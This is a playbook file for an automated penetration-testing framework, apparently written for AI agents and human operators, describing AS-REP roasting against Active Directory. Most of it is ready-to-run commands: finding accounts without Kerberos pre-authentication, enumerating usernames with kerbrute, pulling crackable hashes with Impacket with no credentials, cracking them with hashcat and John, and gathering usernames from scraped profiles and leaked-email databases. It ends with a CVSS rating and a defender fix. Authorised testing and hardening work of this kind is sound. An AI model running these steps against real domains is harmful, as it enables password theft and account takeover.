---
name: AS-REP roasting
description: Requests AS-REP data for accounts without Kerberos pre-authentication and cracks it offline. Use when such accounts exist and cracking is approved.
category: Active Directory
keywords: ["DONT_REQ_PREAUTH", hashcat, Active Directory]
triggers:
  - "port:88"
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# AS-REP roasting

## Prerequisite
**None** — no valid domain account needed. Network reachability to a DC on
TCP/UDP 88 is enough. This makes AS-REP roast more powerful than
kerberoast in some engagements (zero-auth pre-recon win).

## 1. Identify vulnerable users

Direct LDAP (if you have any cred or anonymous-bind allowed):
```bash
ldapsearch -x -H ldap://DC_IP -D 'USER@DOM' -w 'PASS' \
  -b 'DC=corp,DC=local' \
  '(&(samAccountType=805306368)(userAccountControl:1.2.840.113556.1.4.803:=4194304))' \
  sAMAccountName
```

PERSON ONLY: this step is done by a person, and only where the engagement's rules explicitly allow it. The agent never runs it.

Or brute-force user discovery (only when no LDAP access):
```bash
# Username list from OSINT, kerbrute validates which exist
kerbrute userenum --dc DC_IP -d DOM users.txt
```

## 2. Request AS-REP
**Impacket** (zero-auth path):
```bash
GetNPUsers.py DOM/ -dc-ip DC_IP -usersfile /tmp/users.txt \
  -format hashcat -no-pass -outputfile /tmp/asrep.hashes
```

**With creds** (more reliable, also enum):
```bash
GetNPUsers.py DOM/USER:'PASS' -dc-ip DC_IP -request \
  -format hashcat -outputfile /tmp/asrep.hashes
```

Output format: `$krb5asrep$23$USER@DOM:<ciphertext>` (RC4).

## 3. Crack offline (hashcat mode 18200)
```bash
hashcat -m 18200 -a 0 /tmp/asrep.hashes /usr/share/wordlists/rockyou.txt \
        --rules-file /usr/share/hashcat/rules/best64.rule

# John alternative
john --wordlist=rockyou.txt --format=krb5asrep /tmp/asrep.hashes
```

AS-REP-roastable users tend to be:
- Legacy service accounts (sysadmin set DONT_REQ_PREAUTH to "fix" a
  ticket issue in 2014, never reverted)
- Test / dev accounts with weak passwords
- Accounts created from a misconfigured PowerShell script

Crack rate is typically **higher** than kerberoast — these users are often
forgotten accounts with weak passwords.

## 4. Userlist sources when zero-auth
Without LDAP, your userlist comes from:
- `kerbrute userenum` against common lists (jsmith.txt, statistically-common-usernames) (person only)
- LinkedIn scrape → format conversion (`firstname.lastname`, `flastname`)
- Github commit emails from company orgs
- Email leaks (HIBP, Dehashed if op-authorized)
- Subdomain enumeration → username patterns in metadata

## 5. Promote
```
# record this in Oddjob: add_finding or record_fact
```

## CVSS
- Multiple roastable + crackable: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H` = 10.0
  (PR:N because no creds needed)
- One roastable, uncrackable: Informational + fix recommendation

## Defender fix
Remove `DONT_REQ_PREAUTH` flag:
```powershell
Set-ADAccountControl -Identity USER -DoesNotRequirePreAuth $false
```
Audit policy: `UserAccountControl & 0x400000` should be zero on all real users.
